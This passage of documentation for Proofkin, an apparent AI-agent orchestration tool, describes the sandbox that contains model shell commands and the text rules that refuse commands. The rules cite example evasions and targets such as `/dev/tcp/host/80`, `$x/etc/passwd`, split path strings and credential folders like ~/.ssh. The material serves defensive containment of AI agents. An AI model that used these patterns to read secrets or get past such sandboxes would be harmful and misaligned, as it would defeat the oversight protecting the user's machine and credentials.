  [Work IQ server](#work-iq-as-a-tool-for-tasks-mcpworkiq): offer it with `proofkin mcp
  add app workiq --plugin workiq`, and tasks reach Work IQ through your sign-in and the
  gateway, with only the tools that read.
- **Turning a plugin off** withdraws its skills, agents and the servers it offered; turning it on
  offers them again. **Updating** keeps each offer's access, tools and values, and pauses
  servers that would now start differently until you look at them and resume them.
  **Removing** a plugin removes the servers it offered.
- In the web UI, **Plugins & tools › Plugins** fetches a plugin for review (what it
  contains, the values its servers need, what isn't used) before you import it, lists a
  marketplace's plugins to pick from, and turns plugins on and off, updates and removes
  them.

## The shell sandbox (`full`)

Peers' shell commands never run directly on your machine. Each provider runs them in its
OS sandbox: Windows ProcessContainer, Linux Bubblewrap or macOS Seatbelt for Copilot, and
Claude's sandbox runtime (on Windows a separate low-rights user) for Claude:

- **Writes only inside the workspace** (plus temp folders and toolchain caches such as
  Cargo's registry), so a command can't change files elsewhere, even when obfuscated.
- **No network**: no outbound or local-network connections, so nothing can be uploaded and
  nothing downloaded. Builds work when their dependencies are already cached and no build
  script downloads anything. Builds of Proofkin's own repository don't download the Copilot
  runtime, so they work in a model's shell
  ([a model's own builds](troubleshooting.md#a-worker-that-cant-build)).
- **No way out**: requests to run a command outside the sandbox are refused.
- **Credential folders unreadable** (`~/.ssh`, `~/.aws`, `~/.azure`, `~/.config/gh`,
  `~/.proofkin`, ...): for Copilot wherever the sandbox reports the `denied_paths`
  capability (Linux, macOS, and Windows with Copilot CLI 1.0.112+ on a current Windows
  build), and on every platform for Claude, whose sandbox also denies the long outputs of
  Copilot's sessions (`~/.proofkin-outputs`, below).
- **Rust toolchain access** (Copilot): the Copilot CLI makes its own development tool
  grants, which can include all of Cargo's home. Proofkin adds read-only grants for
  Cargo's config files (`config.toml` and the older `config`, in `CARGO_HOME`, else
  `~/.cargo`) and for Rustup's home
  (`RUSTUP_HOME`, else `~/.rustup`), whose toolchains the Rustup proxies in Cargo's `bin`
  run, each where it exists, so Cargo can build and test code whose dependencies are
  cached, on Windows too. Proofkin denies Cargo's existing credential files
  (`credentials.toml` and `credentials`, which hold registry tokens) wherever the sandbox
  reports `denied_paths`. No grant Proofkin adds is or holds Cargo's home, or is, holds
  or lies in a credential folder or file above.
- **Toolchain homes that are links** (Copilot, issue #3343): granting both paths alone
  may not let Rustup follow a Windows junction into a Dev Drive. If either toolchain home
  or a folder on the way to it is a junction or symbolic link, Proofkin starts the Copilot
  CLI with the reachable homes in `RUSTUP_HOME` and `CARGO_HOME` (for example,
  `D:\proofkin\rustup` and `D:\proofkin\cargo`) and the resolved Cargo `bin` first on
  `PATH`. This lets the CLI discover the tools and the model's shell run them without
  going through the link. With neither home linked, Proofkin leaves the Rust environment
  alone. `proofkin doctor` shows an `OK` line for each working link with the paths the CLI
  gets. Only problems produce a warning at agent startup.
  Proofkin adds the same grants by both paths or by neither: nothing more in the target
  folder, never Cargo's home itself. Where the sandbox supports `denied_paths`, Proofkin
  denies Cargo's existing credential files by both paths. Neither path is granted where
  either is, holds or lies in a credential folder or file above, with the
  links on the way to that folder or file followed too, so a `~\.ssh` that is a junction into
  the Dev Drive folder of Rustup's home keeps that folder ungranted. A shell command may also
  run a program right in Cargo's `bin`, or in a toolchain's `bin` in a Rustup home the sandbox
  grants, by its full path (`…\.rustup\toolchains\…\bin\rustfmt.exe`, or `…\bin\rustfmt` as a
  shell finds it), quoted where the path has spaces (`& 'C:\Rust Tools\…\rustfmt.exe'`). Only
  programs: on Windows files ending in `.com`, `.exe`, `.bat` or `.cmd`,
  elsewhere files with an execute permission, and the program the shell runs for the path as
  written, so on Unix a `..` after a link in it leads where the link does. The homes
  themselves, the toolchain's other files (its DLLs, say) and a link in a `bin` to a
  program elsewhere stay refused. If a linked home's target is missing, unreadable or
  can't be granted (no drive letter, a Rustup home that is or holds Cargo's home or meets
  a credential store, or a Cargo home that is or lies in a credential store by either
  path), Proofkin doesn't redirect that home. `proofkin doctor` shows a `MISS toolchain
  home` line naming the home, its target if known and what to do.
- **The sources of the project's dependencies, read-only** (Copilot): Proofkin also grants
  read-only the two folders of Cargo's home that hold the sources of the crates Cargo
  downloaded, `registry/src` and `git/checkouts` (in `CARGO_HOME`, else `~/.cargo`), each
  where it is a real folder and not a link. The model can read a dependency's code with its
  shell and its read and search tools, which also accept paths in these folders and still
  refuse to write there. Nothing else in Cargo's home becomes readable through this grant,
  credential files above all.
- **Tools Proofkin brings, fixed and checked** (Windows, [#4895](https://github.com/mcbelton/proofkin/issues/4895)):
  when the machine has no PowerShell 7 or Python that will do, or no Node.js, Proofkin downloads its own copy
  ([when and where](install.md#the-tools-a-models-shell-needs-on-windows)). What it fetches is
  fixed in the release you run; no plan, peer, repository, model or setting names it:
  - **One version of each, with its address and SHA-256**, in the table
    [src/llm/policy/tools.rs](../src/llm/policy/tools.rs). It comes from the tool's own releases
    (`github.com/PowerShell/PowerShell`, `nodejs.org`), or for Python from the portable builds of
    `github.com/astral-sh/python-build-standalone`, over HTTPS at every redirect.
  - **Checked before it is unpacked.** A download with another SHA-256 is refused, and the bytes
    that were checked are the ones unpacked. A name in the archive that leads out of the folder, or
    a link, is refused. It is unpacked beside its place and renamed as a whole, so a half-finished
    copy is never used, and two agents that start together don't disturb each other.
  - **Only in its own folder**, without administrator rights. Where `tools\<name>` or its version
    is a link or a file, or the version's a folder that Proofkin didn't make, it uses, writes,
    grants and removes nothing there, nor does it lock a file through a link. It removes an older
    version only if it brought that one itself and no run uses it.
  - **The sandbox may read and run the copy, never write it**, on the terms of a machine's own copy
    (below), so a command can't replace a tool that a later one runs.
- **Fails closed**: if a host has no sandbox, Copilot tasks drop the shell tool (printed
  as `copilot: no OS sandbox on this host`) and Claude tasks fail rather than run
  unsandboxed. Run `copilot update` so Proofkin can check sandbox support at startup.
- **Only the model's commands**: the MCP servers a task may use (its folder owner's, and
  the one that runs its checks while it works) run outside the sandbox, with your rights,
  as the checks after the model do; so a check that builds into a folder outside the
  workspace (a shared `CARGO_TARGET_DIR`, say) works while the model works too.
- **Tests that need loopback run through the checks tool** (issue #1768): the sandbox blocks
  loopback with the rest of the network, so a test that starts a local server or connects to
  `127.0.0.1` fails in the model's shell. Loopback stays blocked because it would let a model
  reach the agents' own loopback services: their MCP server, A2A and the web UI (on Windows,
  tests that clone a local repository are blocked too: see the next item). Instead, at
  `full` access, a Copilot or Claude model's `run_check` tool (MCP server `proofkin-checks`,
  see **Checks while it works**) runs, outside the sandbox, for a plan step with checks and
  for each pull request round (review, CI fix, merge):
  - the step's checks with a fixed command (in a round, the round's);
  - check `changed` on the workspace as it is now, comparing it with the commit the task
    started from, as the runtime runs it after the model (not in a round, but in a CI fix of
    the claims, from the commit the round started from);
  - in a CI fix of the claims, check `claims gate`: the claims gate on the workspace's claims
    files against the tests CI ran, without running any test
    ([details](ci-fix-logs.md#a-failure-of-the-claims-gate-alone));
  - up to 20 tests named in one call. A Rust test goes by its full name (letters, digits,
    `_`, `::` and `-`), and the named ones run together in one run of the folder's test
    command with an exact filter: its `test` check, or else the first check that runs
    `cargo test` or `cargo nextest run` with options only (less `-q`, so the test harness
    says how each test went). A folder without one runs no Rust tests by name, and the tool
    says so. With `cargo test`, a test also goes by `TARGET::NAME`, as the claims name it
    (`pull_reviews::NAME`, `lib::MODULE::NAME`, `bin::NAME`): the tool lists that target's
    tests first (`-- --list`) and refuses a name it doesn't list, running none of the call's
    tests. A test file goes by its path under `tests/`, with
    `/`: a `.rs` file of an integration test target (`tests/NAME.rs`, a file in
    `tests/NAME/` beside its `main.rs`, or a file under `tests/` that either root loads
    through `mod`, `#[path]` or `include!`) runs as that whole target. A shared module runs
    in the first target by name; paths for the same target run it only once. Where only a
    `cfg` the tool can't evaluate, such as a feature, decides which targets load the file, the
    tool lists their tests and runs the first target that has the file's, and refuses the file
    if none has any. `cargo nextest run` can't list them first, so it runs each of those
    targets, and the file passes only if one of its tests ran. A Node.js test file
    (`.test.cjs` or `.test.mjs`) runs alone with `node --test`. Anything else is refused
    before anything runs, and the call isn't counted: a space, a shell character, a
    backslash, a `..` segment, an absolute path, a path outside `tests/` or to no file there,
    an argument the tool doesn't take, no names at all, or more than 20;
  - one named test again and again (`repeat`, at most 100), to show how flaky it is: it
    stops at the call's time limit and says how many runs it made, passed and failed, the
    slowest, and what the first failure printed.

  These run as the checks after the model do: outside the sandbox, with your rights, in the
  workers' check slots, each call one run of at most 30 minutes, at most 10 calls a task:
  a retry, or another model the task falls back to, gets only the calls left.
  They are never evidence: only the checks the runtime runs after the model count. Models are
  told: the instructions of a plan step, a review round, a CI fix and a merge fix say that its
  shell's sandbox blocks loopback,
  other network access and (on Windows) Git's `sh.exe`, and to run the tests that need them
  through `run_check` (check `changed`, named tests, or a loop of one); a CI fix's prompt
  names the tests CI's log says failed (from cargo test,
  nextest or `node --test` output, at most 20, and only names the tool would run) and says
  to run them through the tool ([a test the sandbox
  blocked](troubleshooting.md#a-test-the-sandbox-blocked)).
- **A step's card says when its model works without the checks tool** (issue #2781): before
  a plan step's model or a pull request round's model runs, the agent starts the tool's
  server once itself (the MCP handshake and its tool list, within 30 s), since the model's
  provider starts it out of the agent's sight. If it fails, the model runs without it, and
  its instructions don't mention `run_check`; the card says why, as does the step's output
  or the round's result: `checks tool unavailable: task-checks exited 2 at start: error:
  unexpected argument '--named-tests' found` (its exit code and first line on stderr, with
  secrets hidden), or that it didn't answer, refused to start or serves no `run_check`.
  While it works, a model not offered the tool says why on the card too: `checks tool not
  offered:` no task-checks program, the task (or round) lacks full access, the task has no
  check the tool runs, or the provider is Codex. The card's warning gives the reason and says
  that tests needing loopback, or Git's `sh.exe` on Windows, can't run in the model's shell,
  only in the checks after it. A failed start's warning stays after the round or the step
  ends, read from the round's or step's result ([a step or round without the checks
  tool](troubleshooting.md#a-step-or-round-without-the-checks-tool)).
- **The checks tool serves the checks it can** (issue #3052): a check whose name it can't
  serve (a name has only letters, digits, `-`, `_` and `.`, at most 64 characters, and
  doesn't start with `.`) no longer stops it at start. It
  serves the task's other checks, and its description, its answer to a call naming that
  check, and the step's or round's activity and result say which it left out and why. A
  CI-fix round's own check of the failing tests is now named `failing-tests` (or
  `failing-tests-2` where the folder has a check of that name), so its model
  runs it through the tool.
- **Tests that clone a local repository run through the checks tool too** (Windows, issue
  #1940): a test whose setup runs `git clone` over a local path can't run in the model's
  shell. In Proofkin these are the tests in `tests/pull_reviews.rs` and
  `tests/azure_repos.rs`, and the parts of `tests/agents.rs` that clone. The clone starts
  Git's MSYS `sh.exe`, and the sandbox denies it
  `NtCreateDirectoryObject(\BaseNamedObjects\msys-2.0…)` (`0xC0000022`), so the test fails in
  about half a second, before it reaches the code it tests; a fetch or push over a local path
  fails the same way. No sandbox policy can allow it: a policy grants file paths, and that
  named object isn't one. Such a test runs through `run_check` above, with a `cargo test`
  check:
  - **by name**, as the claims name it: `pull_reviews::NAME`, `azure_repos::NAME` or
    `agents::NAME`, up to 20 a call. The tool lists each target's tests first, refuses the
    call if one name isn't listed, and otherwise runs them with `--exact`, in one `cargo test`
    run per target. A unit test's full name, as CI's log prints it (`ui::tests::NAME`), runs
    the library's test even beside a `tests/ui.rs`. It answers how each test went and what a
    failure printed;
  - **in a loop**, for a stress step: one test with `repeat` N (at most 100) runs N times in
    a row. The loop stops early at the call's time limit, at a run that doesn't finish, or
    when the test doesn't run, and the tool answers with the runs it made of the N asked,
    how many passed and failed, the slowest run and what the first failure printed.

  A call, a whole loop included, is one of the task's 10 runs and takes at most 30 minutes.
  Nothing else runs outside the sandbox: the tool runs only the folder's own test command,
  with the target and the names it checked against that target's list, as a program and its
  arguments with no shell, and the model's own commands stay in the sandbox. Proofkin fixes
  this in the checks tool rather than in the tests because a stress loop needs the tool
  anyway, and named runs share its listing and runs; and because the code under test clones,
  fetches and pushes over local paths too (`src/github/git.rs`, `src/worktree.rs`), as other
  tests do, so rewriting these tests' setups would leave the next such test blocked
  ([a test that fails at its git
  clone](troubleshooting.md#a-test-that-fails-at-its-git-clone-in-the-sandbox)).
- **The same Node.js as the agent**: a Copilot model's shell finds the Node.js the agent's
  own `node` runs, put first on its `PATH`, even when `node` is a version manager's shim
  (nvm for Windows, Volta) that can't find which version to run inside the sandbox.
- **The linker, the Windows SDK and Node.js, read and run only** (Copilot on Windows,
  issue #1319): rustc's MSVC target links with `link.exe` and the Windows SDK's libraries,
  in folders the sandbox otherwise hides, so a model's `cargo test` stopped at
  `linker 'link.exe' not found`. Proofkin finds the linker as rustc does (the `cc` crate's
  MSVC discovery) and grants read-only, which lets the shell read and run but never write:
  the linker's own folder and the folders on the `LIB` and `PATH` it runs with that lie in
  Visual Studio (a folder named `Microsoft Visual Studio…`) or Windows Kits, nothing else
  of that `LIB` and `PATH`; and Node.js's own folder, that of the first `node` on `PATH` (its
  link followed, or, for a version manager's `node.cmd`, the one that script says it runs, and no
  relative folder searched). A folder that is, holds or lies in a credential folder or file above
  isn't granted, so those stay denied. On
  Linux and macOS, whose sandboxes read system folders anyway, nothing is added.
- **PowerShell 7 for the shell, read and run only** (Copilot on Windows, issue #4895):
  Windows PowerShell 5.1 takes a program that writes to its error stream under `2>&1` for a
  failure, even when it ends with 0. So Proofkin looks for PowerShell 7.4 or later
  installed for all users, in a folder of `%ProgramFiles%\PowerShell`, and takes the newest.
  It passes over previews, whatever their folder is named, and installs from the Microsoft Store
  or for one user, which the sandbox can't start. The Copilot CLI starts with that folder first on its `PATH`, and the
  sandbox may read and run it but never write it. Without such an install, or without any
  Node.js on `PATH`, it is Proofkin's own copy (above) where there is one, with Node.js's
  folder after PowerShell's on `PATH`: the version this release names or, until that is there,
  the newest other one Proofkin brought that will do. A folder the sandbox refuses isn't put on
  `PATH` either.
  Proofkin looks for these folders before each Copilot run. When they aren't the ones the CLI
  started with, or the sandbox may now run others of them than the CLI has on its `PATH`, new runs
  get another CLI, and the runs under way keep theirs; if no other one
  starts, new runs go on on the one there is, with the tools it started with: so the `PATH` of a
  model's shell and what its sandbox may run are always of the same tools. A CLI holds the copies
  it started with, which keeps them from being removed, and never starts with one that is being
  removed just then. **Without a PowerShell 7 the worker takes
  no Copilot task whose model gets a shell**, a pull request step whose rounds Copilot runs among
  them, rather than run it in Windows PowerShell 5.1: it refuses it with what helps, and still
  takes tasks that only read and those in folders without full access. A check that got no answer
  from the sandbox (the shell didn't start, a command ran beside the sandbox, or it hung) doesn't
  count as no PowerShell 7 while the machine has one that will do. A host without a sandbox gives
  its models no shell, so it refuses nothing for want of one, also after a later check that got no
  answer. Such a check is made again while the worker runs. A run with a shell is refused too if
  PowerShell 7 went after its task was taken: before its model starts the first time, the task goes
  back to the boss as refused, which uses no attempt and doesn't count toward the hourly quota.
  Once there is one, and its sandbox starts it, the
  worker takes such tasks without a restart. The worker's boss knows from its load, and places such steps
  elsewhere ([Placing steps](plans.md#plan-powershell)). On Linux and macOS nothing changes. This
  is about Copilot's shell only. A Windows worker without PowerShell 7 still takes Claude's and
  Codex's tasks: Claude runs commands with its own Bash tool, and Codex picks its shell itself,
  in its own sandbox and at every access level. Proofkin doesn't check those.
- **Python for the shell, read and run only** (Copilot on Windows, issue #4894): the newest Python
  3.11 or later installed for all users, in a folder of `%ProgramFiles%` named `Python3…`, that
  starts in the sandbox, else Proofkin's own copy (above). An install for one user, the Microsoft
  Store's shortcut and a link to either never count, nor does a link to any folder but another
  `Python3…` one, as it may hold more than Python. One whose folder has a home folder's credential
  store at its top doesn't count either, Proofkin's copy and the `python3`'s folder included;
  deeper ones aren't looked for. Each session's grants look again, so one that came since the
  Python was found keeps its folder out. A Python installed while the agent runs is used
  once a check saw it start, by `python` and `python3` too, when another one did before. The
  sandbox may read and run, never write, that Python's own folder and the one that holds only the `python3` made for it
  (`tools\python3\…` beside the program, or in `%LOCALAPPDATA%\proofkin` where that can't be
  written to), on the terms above; both come after PowerShell's and a brought Node.js's on `PATH`.
  Proofkin makes no `python3` where a link leads elsewhere, nor from a launcher that a link has
  outside that Python's folder. A command may name that `python.exe` by
  its full path, and no other file in its folder. The shell has no `PYTHONHOME`. What runs outside
  the sandbox, the MCP servers and the checks a model runs through `run_check`, is given the
  machine's own `PATH`, without that Python first, and its `PYTHONHOME`. Where one of them isn't
  valid Unicode, they can't be given it: the CLI doesn't start, and the error names the variable.
- **A developer prompt's MSVC environment** (Copilot on Windows, issue #1524): in the
  sandbox, rustc and the `cc` crate in build scripts can't search for Visual Studio (its
  setup API, `vswhere` and the registry fail there), so a model's builds still stopped at
  `linker 'link.exe' not found`, then at `failed to find tool "cl.exe"`. Proofkin also
  finds the C compiler `cl.exe` with the linker, and starts the Copilot CLI, whose
  environment the model's shell gets, with the variables a Visual Studio developer prompt
  sets: `PATH` with the toolset's `bin\HostX64\x64` (or the host's) and the Windows SDK's
  `bin` first, `LIB`, `INCLUDE`, `LIBPATH` and `VCINSTALLDIR`. With `VCINSTALLDIR` set,
  rustc and the `cc` crate take `link.exe` and `cl.exe` from `PATH`, as in a developer
  prompt. The values are the ones the `cc` crate's discovery gives the linker and the
  compiler, which keep the agent's own after the toolset's; `LIBPATH` (the toolset's
  library folders) and `VCINSTALLDIR` (Visual C++'s folder), which it doesn't give, come
  from the toolset found. The sandbox reads and runs, never writes, each folder these
  variables name in Visual Studio or Windows Kits, `cl.exe`'s and the `include` folders
  among them, and no folder they name elsewhere. The variables are set only in the CLI's
  environment, never in front of a command, where a `$env:PATH = …` would make the
  command name every `PATH` folder, which is refused (issue #1507). The CLI gets them when
  the agent starts: after updating Visual Studio, restart the agent.
- **A temp folder of the model's own**: each shell command runs with `TMP` and `TEMP`
  (and in bash `TMPDIR`) set to `.proofkin-tmp` in the task's workspace, made if missing,
  since the sandbox's own temp folder can be out of reach (the linker writes there). It
  needs no new grant, as the model may write in its workspace anyway; a task's commit
  always leaves it out, like a build cache, and it is removed when the model's run ends
  unless it was there before. The check of a command reads `$env:TEMP`, `$env:TMP`, `%TEMP%`,
  `%TMP%` and `$TMPDIR` as this folder ([the rule](#when-a-shell-command-is-refused)), while
  a command that names the machine's temp folder by its full path is refused (issue #1507).
  The model sees each command with this setting in front, as if it had written it, so a
  full-access task's instructions tell it that the folder is Proofkin's: not to set the
  variables itself, not to delete the folder, and not to report it as its change (issue #1533).
  They also say that the model's Copilot session folder, where the Copilot CLI tells it to
  keep files, can't be reached from its shell or file tools, and to keep them in
  `.proofkin-tmp` instead (issue #5151). A command that deletes the temp folder anyway doesn't
  break the next one, which makes it again before the model's own part runs. A task's
  [images](web-ui.md#attachments-in-a-message) are written there too, owner-only, and go with its run.
- **Long outputs of Copilot's tools** (issue #4836): when a tool's output is longer than
  about 20 KB, the Copilot runtime saves it in a file and answers the model with the start of
  it and the file's name. The model can read and search that file with its read and search
  tools and, at `full`, with a shell command that names it by its path, so it needn't run the
  command again with a filter: the sandbox grants the shell the session's own folder,
  read-only. What the runtime saves isn't redacted: it is what the command could print to the
  model anyway, and Proofkin sends the file nowhere. The machine's temp folder stays refused:
  the model can't read a file there, as it holds other programs' files.
- **A private folder for them**: each session's file is in a folder of its own with a
  random name, `~/.proofkin-outputs/<profile>/outputs-<id>` (in `PROOFKIN_HOME` if that is
  set), owner-only, and never in its workspace, a worktree of its own included. It isn't in the
  profile, as the sandbox denies the shell all of that. The runtime writes the file
  outside the sandbox, which covers shell commands only, so in the workspace a script the
  model runs could put a link in the folder's place and have the output written where the
  link leads. In a shared folder, other sessions could read the file or remove it, and the owner
  could commit it. The session's read policy and sandbox allow that one folder, and nothing
  beside it or any other session's, even where the session's own workspace holds them. It is
  removed when the run ends, also when that fails; after a cancel, once the session stopped (at
  most 30 seconds). What a crash left goes when the profile's next such folder is made, or with
  the profile. If the folder can't be made, would be in a folder that this profile or another
  one beside it shares (checked when a run makes it; also if the profiles can't be listed or
  what they share can't be read) or, at `full`, in a credential folder the sandbox denies, or a
  link is in place of `.proofkin-outputs` or the profile's folder in it, the CLI is told to save
  no file, and each long result of a tool that
  succeeded is cut to its first 20 KiB, counted over all its fields and parts together, with
  the model told so and to narrow its command. A shell tool's result keeps its last line, which
  says how the command ended or in which shell it runs on. A
  chat question's are always cut so, as its model has no tool to read a file with. A tool that
  failed isn't cut by Proofkin: the CLI lets it add to such a result, not change it.
- **`proofkin doctor` says whether a model can link here** (Windows): a line such as
  `OK   model linking (Rust) a model step can link and run tests: its shell gets a
  developer prompt's PATH, LIB, INCLUDE, LIBPATH and VCINSTALLDIR from the Copilot CLI, and
  its sandbox reads C:\...\link.exe, C:\...\cl.exe and 14 folders of Visual Studio and
  Windows Kits; Node.js in C:\Program Files\nodejs`, or `MISS` with why not: no MSVC linker
  found (install Visual Studio Build Tools with the C++ workload and a Windows SDK), a
  linker or C compiler outside Visual Studio and Windows Kits or in a credential folder, no
  Windows SDK, no C compiler (`cl.exe`), a variable of the developer prompt's environment
  the Copilot CLI would start without, or a folder one names in Visual Studio or Windows
  Kits that the sandbox can't read (issue #1524). It doesn't count against **Ready.**: only
  Rust steps need it.
- **`proofkin doctor` checks the shell's tools in the sandbox** (Copilot, issue #4895). A tool
  can run on the machine and still not start in the sandbox, so doctor starts the Copilot CLI
  with a `full` step's sandbox, environment and `PATH`, signed in as nobody and without a
  model, and asks each tool in the table for its version there. It prints a line for each:
  `OK` with the version (and the size of a copy Proofkin brought), or `MISS` with the reason
  and the one command that helps. A tool is `OK` only when the CLI says its command ran in the
  sandbox. One that doesn't answer in 60 seconds is stopped and is `MISS`. Python is asked by the
  full path of the one that the shell was granted, and `python` and `python3` must both run that
  one. On Windows a missing
  PowerShell 7 or Git counts against **Ready.**; Node.js, Python and the Rust tools don't, as only their
  own work needs them. Elsewhere none does. A worker does the same check when it starts, and again
  when its tools change, and tells the result, never a folder of the machine, to the bosses that
  get its machine's readings. Another person's peer that doesn't get them learns only whether
  there is a PowerShell 7 or one is on its way, and what helps, as a refused task says too: no
  version, no size and no other tool.

### When a shell command is refused

The sandbox is what keeps a command in its workspace: a script handed to Python can build any
path without Proofkin seeing it. Before a command runs, Proofkin also reads its text, and
refuses one that plainly names a place outside the workspace, early and with a reason
([#4822](https://github.com/mcbelton/proofkin/issues/4822)).

Some words are refused whether or not something is there:

- the home folder and its variables (`~`, `$HOME`, `$env:USERPROFILE`, `%APPDATA%`,
  `[Environment]::GetFolderPath(...)`, ...), another account's (`~root/x` in a POSIX shell), and
  a `cd` or `Set-Location` without a folder, which may go there;
- a credential file;
- a `.proofkin` folder other than the workspace's own, and `.proofkin/profiles` (below);
- an argument whose `..` leads out of the workspace, also after a variable, which may hold the
  workspace itself (`$PWD\..\x`);
- a path on another machine (`\\server\share\x`, `file://server/share/x`, or `/dev/tcp/host/80` in
  a POSIX shell) or of a device (`\\?\C:\x`), and one that Proofkin can't look up. On Windows,
  slashes lead to another machine only with its name and a share's after them, so `'///'`,
  `'//!'` and a regex's `\\target\\` don't.

The rest follows these rules:

- **A word is refused for its place only if something is there**: the file or folder it names
  as a path, outside the workspace and the folders above that a command may read, or the
  folder that would hold it, unless that is the drive's root. So `'\r\n'`, a PowerShell range
  (`$l[($a-1)..($b-1)]`), a regex's `\|` and the `f:` of `with open(path) as f:` run. A variable
  in a path may be any name, so `C:\Users\$name\x` is refused if anything is in `C:\Users`. What
  a POSIX shell makes of a list in braces (`.{.,x}/y`), a variable's default (`${x:-..}/y`) or
  numbered characters (`$'\x2e\x2e/y'`) counts as the word it gives. A variable at a word's start
  that the command doesn't surely set before it, in the same shell, may be empty, so
  `$x/etc/passwd` counts as `/etc/passwd` too. An assignment that comes later, may be skipped
  (`a && x=build; ...`, also after a `cd`, which may fail), is in a branch, loop or subshell that
  has ended, or is only in a text or a comment doesn't count, unless every branch has one (`if a; then x=b; else x=c; fi`, a
  `case` with `*)`, a `switch` with `default` on a quoted text, a number or an environment variable,
  as one on an empty list runs no branch) or a test says that the variable has none
  (`[ -n "$x" ] || x=build`). A loop's variable and a parameter with a default have a value too,
  and so does a variable set from a command in a plain assignment (`x=$(git rev-parse HEAD)`), the
  task's temp folder (`d=$TMPDIR`) or another variable that has one, up to 50 of them in a row. In a
  branch, after a test or from another variable, a command's output may be nothing, except
  `$(mktemp -d)` and `$(pwd)`. In PowerShell no variable surely has a value in a command that clears
  or removes one (`Clear-Variable`, `Remove-Variable`, `clv`, `rv`, `variable:x`). An argument of the
  shell's may be nothing: after `d="$1"`, only `mkdir $d/bin` runs, which makes a folder and reads
  nothing. Any other command with `$d/etc` (`ls`, `cp`, `cd`) doesn't, and nothing with
  `$d/etc/passwd` or `$d/*` does. Nor does a part of another variable (`${x%/*}`, `$args[0]`)
  surely give a value there.
  Where the command gives a variable a plain text once (`$ui='ui'`), a `..` after it counts from
  that text (`$ui\..\tools\check.js`). In a POSIX shell
  `$PWD` is set unless the command unsets it, and `$pwd` is a variable like any other. A
  file URL (`file:///etc/passwd`, `file:/etc/%70asswd`) counts as the path it names.
- **A relative path counts from the folder the command is in.** After `cd`, `Push-Location` or
  `Set-Location` to a plain folder of the workspace, `..` counts from there, also after an `&&`
  (`cd ui && npm run build && cd ..`), unless a later command may run without it
  (`x && cd ui; y`). The workspace's full path may go through a link above it, such as macOS's
  `/tmp`. A POSIX shell has
  only `cd`, `pushd` and `popd`, in lowercase, and its commands follow a link before a `..`
  after it, so `link/../x` must stay in the workspace both by its text and that way. Where Proofkin
  can't follow the command, the path counts from the workspace's root and from each folder
  the command names, and must stay in the workspace from all of them. So it does after a
  command that may have moved the folder first (`mv ui u2; cd ui`, a build script, `cargo test` and
  cargo's other builds, which run the project's code) or changed what `cd` does
  (an alias, a function, `CDPATH`), and for one that may move or remove the folder it went into
  (`cd ui; mv ../ui ../../u2`; `cd ui; rm -rf dist` can't). A .NET method such as
  `[IO.File]::ReadAllText(...)` doesn't follow a `cd`, nor does what a cast makes
  (`[IO.StreamReader]'x'`, `([xml]'<a/>').Load('x')`), so the workspace's root counts for a
  command that uses one, too, unless its type takes no path (`[int]`).
- **A name right under a root is refused if a name there starts with it**, as an argument:
  the shell may put the rest after it (`'C:\Us' + 'ers\x'`, `'\U' + 'sers\x'`). A single letter
  that a regex or a line end has after its `\` (`\d`, `\n`) is none. Quoted texts that PowerShell
  joins with `+` count as the one path they make (`'\W' + 'indows\x'`).
- **A command that names too many places is refused**: Proofkin looks each place up once, and
  at most 10,000 of them. A script's plain words that start with no name in the command's folders
  need no look of their own.
- **`$env:TEMP`, `$env:TMP`, `%TEMP%`, `%TMP%` and `$TMPDIR` are the task's own temp folder**,
  `.proofkin-tmp` in the workspace, unless the command may set the variable itself. `$tmp`, or
  `$TEMP` in PowerShell, is a variable like any other. In a Copilot command, a value that names
  another environment variable (`$env:TEMP=$env:ProgramData`) is judged by what that one holds.
- **The words of a script aren't arguments.** In a here-string or here-document handed to
  Python or Node, and in a quoted string of several words, a `..` that leads out follows the
  first rule, and a `/` between two values is a division. Nor is a quoted `/` a path that the
  script splits, joins, replaces or compares by (`s.split('/')`), while `os.listdir('/')` is
  refused. A quoted string that is one path with
  a blank in it (`"../a/my file.txt"`) is an argument. Text handed to a shell (`iex`, `cmd /c`,
  `bash`, `powershell -Command`) is read as commands.
- **Text that a command only puts in a file or prints isn't its words**, such as what
  `Set-Content` or `cat > notes.md <<'EOF'` writes. It is refused only for the home folder,
  a credential file, `.proofkin/profiles`, or a full path to something outside the workspace
  or on another machine. This holds only while every command beside it is known to run nothing
  (`echo`, `Get-Content`, `git diff`, ...), as any other may run what was written.
- **A regex pattern isn't a path**: the pattern of `Select-String -Pattern`, `rg`, `grep`,
  `findstr`, `git grep`, `git log -G` or `-S` and `git diff -G`, and the operand of
  PowerShell's `-replace`, `-match`, `-notmatch` and `-split` (#3220). The files, revisions
  and other options of those commands are still checked, and so is a pattern that a variable
  or a splat may turn into a file.
- **A lone `\` is the drive's root**, and refused, but not in a script, nor in quotes where it
  escapes a `|`, `(`, `)`, `{` or `}` (#4456) and no shell runs the text. Nor where a PowerShell
  expression takes a text apart by it (`$x -replace '\\','/'`, `$x.Split('\')`,
  `$x.Replace($root + '\', '')`), which a command's argument isn't (`rg x -replace '\'`). In a
  POSIX shell, `/` and `///` are the root, but for what `echo` or `printf` only prints
  (`echo '///'`).
- **A quoted `..` that PowerShell only shows isn't a path**: one that is a whole statement, at the
  command's top or in a `ForEach-Object` block (`1 | % { $_; '..' }`), unless a pipe, a variable, a
  file or a value in parentheses may hand it to a command (`1 | % { '..' } | ls`).
- **A URL is refused only where the sandbox isn't known to keep the network off.** Elsewhere
  the command runs, and gets the sandbox's own error.

A word may name a `.proofkin` folder only at its start, as the workspace's own
(`.proofkin/plan-conventions.md`, `./.proofkin/skills`, or after a Git revision's colon, as in
`git show HEAD:.proofkin/plan-conventions.md`), and may not lead into `.proofkin/profiles`: the
shell may build the path before the folder (`%HOMEDRIVE%%HOMEPATH%\.proofkin`,
`$(...)/.proofkin`) or go to the home folder first, and reach Proofkin's profiles
(issue #2426). For the same reason, a command that names a `.proofkin` folder, the workspace's
own too, may have no other word that leads into `profiles` (`cd .proofkin; type profiles\...`).
That counts in any letter case, with either slash, and as Windows also reads the name
(`.proofkin.`, `.proofkin::$INDEX_ALLOCATION`, `PROOFK~1`). A name with a wildcard (`.proofk?n`,
`p*`) counts if it matches such a folder that is there, a link too, or if Proofkin can't tell
where it leads, and so does a `**` that a POSIX shell may take into every folder. Name the
workspace's `.proofkin/` from its top, not by its absolute path.

The rules for written text and for URLs need a sandbox that surely denies paths: for Copilot
one that reports `denied_paths`, for Claude always. Elsewhere only this check stands between
written text and a later command that runs it, so that text is read as the command's words,
and a URL is refused.

The paths that the Copilot CLI lists for a command are judged as the command names them.
Claude's commands get the same check in the Node bridge (`bridge/`), and the same tables of
commands test both. What the bridge can't know, it refuses:

